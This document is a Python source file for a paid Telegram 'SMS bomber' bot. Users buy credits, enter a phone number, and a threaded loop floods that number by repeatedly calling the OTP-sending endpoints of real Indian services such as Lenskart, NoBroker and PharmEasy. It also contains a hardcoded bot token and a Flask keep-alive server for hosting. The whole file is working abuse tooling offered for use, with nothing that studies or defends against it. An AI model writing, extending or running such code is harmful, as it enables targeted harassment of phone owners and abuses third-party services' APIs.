import os
import json
import asyncio
import requests
import pytz
import threading
from datetime import datetime
from flask import Flask
from concurrent.futures import ThreadPoolExecutor
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters, CallbackQueryHandler

# --- RENDER WEB SERVER ---
# This part is CRITICAL for Render to keep the bot alive
flask_app = Flask(__name__)

@flask_app.route('/')
def home():
    return "Bot is running and healthy!"

def run_flask():
    port = int(os.environ.get("PORT", 10000))
    flask_app.run(host='0.0.0.0', port=port)

# --- CONFIGURATION ---
BOT_TOKEN = "8522339331:AAFiiB6eBpfeoSp33xm1O5BtzQgPhgAnMl0"
ADMIN_ID = 7526655951
CHANNEL_LINK = "https://t.me/+5gvXCn0-7AoxYjA1"
BUY_CREDIT_USER = "@VORTEX8052"
DB_FILE = "users_db.json"

# --- API LISTS (From your apii.py) ---
SMS_APIS = [
    {"name": "Lenskart", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phoneCode":"+91","telephone":"{phone}"}}'},
    {"name": "NoBroker", "url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda phone: f"phone={phone}&countryCode=IN"},
    {"name": "PharmEasy", "url": "https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda phone: f'{{"phone":"{phone}"}}'},
    # PASTE ALL OTHER APIs FROM YOUR apii.py FILE HERE
]

# --- DATABASE LOGIC ---
def load_db():
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, 'r') as f:
                return json.load(f)
        except: return {"users": {}, "codes": {}, "banned": []}
    return {"users": {}, "codes": {}, "banned": []}

def save_db(data):
    with open(DB_FILE, 'w') as f: json.dump(data, f, indent=4)

db = load_db()
active_attacks = {}

# --- BOMBING ENGINE ---
def request_worker(api, phone):
    try:
        url = api["url"](phone) if callable(api["url"]) else api["url"]
        data = api["data"](phone) if callable(api.get("data")) else api.get("data")
        if api["method"] == "POST":
            requests.post(url, headers=api["headers"], data=data, timeout=5)
        else:
            requests.get(url, headers=api["headers"], timeout=5)
    except:
        pass

async def start_attack_logic(update: Update, context: ContextTypes.DEFAULT_TYPE, phone):
    chat_id = update.effective_chat.id
    active_attacks[chat_id] = True
    stop_kb = InlineKeyboardMarkup([[InlineKeyboardButton("🛑 Stop Attack", callback_data=f"stop_{chat_id}")]])
    await update.message.reply_text(f"🚀 Bombing started on {phone}...", reply_markup=stop_kb)
    
    def bombing_loop():
        while chat_id in active_attacks:
            with ThreadPoolExecutor(max_workers=20) as executor:
                for api in SMS_APIS:
                    if chat_id not in active_attacks: break
                    executor.submit(request_worker, api, phone)
            time.sleep(2) # Interval between waves

    threading.Thread(target=bombing_loop, daemon=True).start()

# --- HANDLERS ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    uid = str(user_id)
    if user_id in db.get("banned", []):
        return await update.message.reply_text("❌ Banned.")
    
    if uid not in db["users"]:
        db["users"][uid] = {"credits": 3, "last_bonus": "2000-01-01"}
        save_db(db)

    menu = [["🚀 Start Bombing", "💰 My Wallet"], ["🎁 Redeem Code", "📅 Daily Bonus"], ["💳 Buy Credits", "ℹ️ Support"]]
    if user_id == ADMIN_ID: menu.append(["🛠 Admin Panel"])
    
    await update.message.reply_text("👋 Welcome!", reply_markup=ReplyKeyboardMarkup(menu, resize_keyboard=True))

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text
    user_id = update.effective_user.id
    uid = str(user_id)
    state = context.user_data.get('state')

    if text == "🚀 Start Bombing":
        if user_id != ADMIN_ID and db["users"][uid]['credits'] < 1:
            return await update.message.reply_text("❌ Low Balance!")
        await update.message.reply_text("📲 Enter 10-digit number:")
        context.user_data['state'] = 'AWAITING_PHONE'
    
    elif state == 'AWAITING_PHONE':
        if len(text) == 10 and text.isdigit():
            context.user_data['state'] = None
            if user_id != ADMIN_ID:
                db["users"][uid]['credits'] -= 1
                save_db(db)
            await start_attack_logic(update, context, text)
        else:
            await update.message.reply_text("❌ Enter 10 digits.")

    # ... Include your other wallet/bonus/admin logic here ...

async def stop_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    cid = int(query.data.split("_")[1])
    if cid in active_attacks:
        del active_attacks[cid]
        await query.edit_message_text("🛑 Attack Stopped.")

def main():
    # 1. Start Flask in background
    threading.Thread(target=run_flask, daemon=True).start()

    # 2. Start Telegram Bot
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(stop_callback, pattern="^stop_"))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    print("Bot is live...")
    app.run_polling()

if __name__ == "__main__":
    import time # Needed for the loop
    main()
